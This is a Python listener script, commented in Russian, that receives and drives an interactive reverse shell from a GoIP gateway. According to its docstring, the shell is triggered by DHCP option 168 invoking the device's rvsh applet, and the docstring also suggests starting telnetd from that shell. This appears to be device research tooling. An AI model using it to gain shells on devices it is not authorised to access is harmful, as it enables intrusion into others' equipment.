#!/usr/bin/env python3
"""Интерактивный приёмник reverse shell от GoIP (апплет rvsh).

GoIP, получив DHCP-опцию cmdsvr (код 168) = "<ваш_ip>:<port>", выполняет
`rvsh <ip:port>` и отдаёт сюда интерактивный shell вендорского sh
(stdin/stdout = сокет), в контексте базовой системы fs1 (есть /bin/update,
/sbin/up, busybox). Этот скрипт даёт ЖИВОЙ shell: вводите команды — видите вывод.

Запускать в СВОЁМ терминале (живой TTY), не в фоне:
  python3 rvsh_shell.py 17000                 # построчный режим (по умолчанию)
  python3 rvsh_shell.py 17000 --raw           # сырой режим: Ctrl-C/стрелки уходят на устройство
  python3 rvsh_shell.py 17000 --loop          # после разрыва снова ждать подключение
  python3 rvsh_shell.py 17000 --cmd "cat /etc/VERSION"   # авто-команда, потом интерактив

Режимы ввода:
  * по умолчанию — построчный (cooked): печатаете строку, Enter — она уходит;
    редактирование строки делает ваш терминал, Ctrl-C завершает КЛИЕНТ.
  * --raw — терминал в raw-режиме: каждый байт (вкл. Ctrl-C, стрелки) уходит на
    устройство; Enter (CR) транслируется в LF; локальное эхо включено.
    Выход из КЛИЕНТА в raw-режиме: Ctrl-]  (обычный Ctrl-C уходит на устройство).

ВНИМАНИЕ: табуляции/истории на этом железе нет (BusyBox v1.00-rc3 msh), а rvsh
даёт «голый» сокет без PTY. Для полноценного терминала с эхо/сигналами
используйте telnet (pty): на стоке `telnet <ip>`, либо из rvsh — `/sbin/telnetd &`.
"""
import sys, socket, select, os, argparse

QUIT = 0x1d  # Ctrl-]  — выход из клиента в raw-режиме


def session(conn, peer, pre_cmd=None, raw=False):
    sys.stderr.write("\r\n*** reverse shell от %s:%d%s ***\r\n" %
                     (peer[0], peer[1], " [raw: выход Ctrl-]]" if raw else " [выход Ctrl-D]"))
    sys.stderr.flush()
    try:
        conn.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    except OSError:
        pass

    stdin_fd = sys.stdin.fileno()
    old_attr = None
    if raw and os.isatty(stdin_fd):
        import termios, tty
        old_attr = termios.tcgetattr(stdin_fd)
        tty.setraw(stdin_fd)

    try:
        conn.sendall(b"\n")                       # разбудить/получить приглашение
        if pre_cmd:
            conn.sendall(pre_cmd.encode() + b"\n")
        while True:
            try:
                r, _, _ = select.select([conn, stdin_fd], [], [])
            except (InterruptedError, OSError):
                break
            if conn in r:
                try:
                    data = conn.recv(4096)
                except OSError:
                    break
                if not data:
                    sys.stderr.write("\r\n*** соединение закрыто (устройство вышло/ребут) ***\r\n")
                    break
                os.write(sys.stdout.fileno(), data)
            if stdin_fd in r:
                buf = os.read(stdin_fd, 4096)
                if not buf:                        # EOF (Ctrl-D в cooked-режиме)
                    try:
                        conn.shutdown(socket.SHUT_WR)
                    except OSError:
                        pass
                    continue
                if raw:
                    if QUIT in buf:                # Ctrl-] — выходим из клиента
                        break
                    # локальное эхо (CR показываем как CRLF, backspace стираем)
                    echo = buf.replace(b"\r", b"\r\n").replace(b"\x7f", b"\b \b").replace(b"\x08", b"\b \b")
                    os.write(sys.stdout.fileno(), echo)
                    buf = buf.replace(b"\r", b"\n")  # Enter -> LF для устройства
                try:
                    conn.sendall(buf)
                except OSError:
                    break
    finally:
        if old_attr is not None:
            import termios
            termios.tcsetattr(stdin_fd, termios.TCSADRAIN, old_attr)


def main():
    ap = argparse.ArgumentParser(description="Интерактивный приёмник reverse shell (rvsh) от GoIP")
    ap.add_argument("port", type=int)
    ap.add_argument("--host", default="0.0.0.0", help="адрес прослушивания (по умолчанию все)")
    ap.add_argument("--cmd", default=None, help="команда, отправляемая сразу после подключения")
    ap.add_argument("--raw", action="store_true", help="сырой режим: управляющие клавиши уходят на устройство")
    ap.add_argument("--loop", action="store_true", help="после разрыва снова ждать подключение")
    a = ap.parse_args()

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((a.host, a.port))
    srv.listen(1)
    while True:
        sys.stderr.write("Жду reverse shell на %s:%d ...\n" % (a.host, a.port))
        sys.stderr.flush()
        conn, peer = srv.accept()
        try:
            session(conn, peer, a.cmd, a.raw)
        finally:
            try:
                conn.close()
            except OSError:
                pass
        if not a.loop:
            break
    srv.close()


if __name__ == "__main__":
    main()
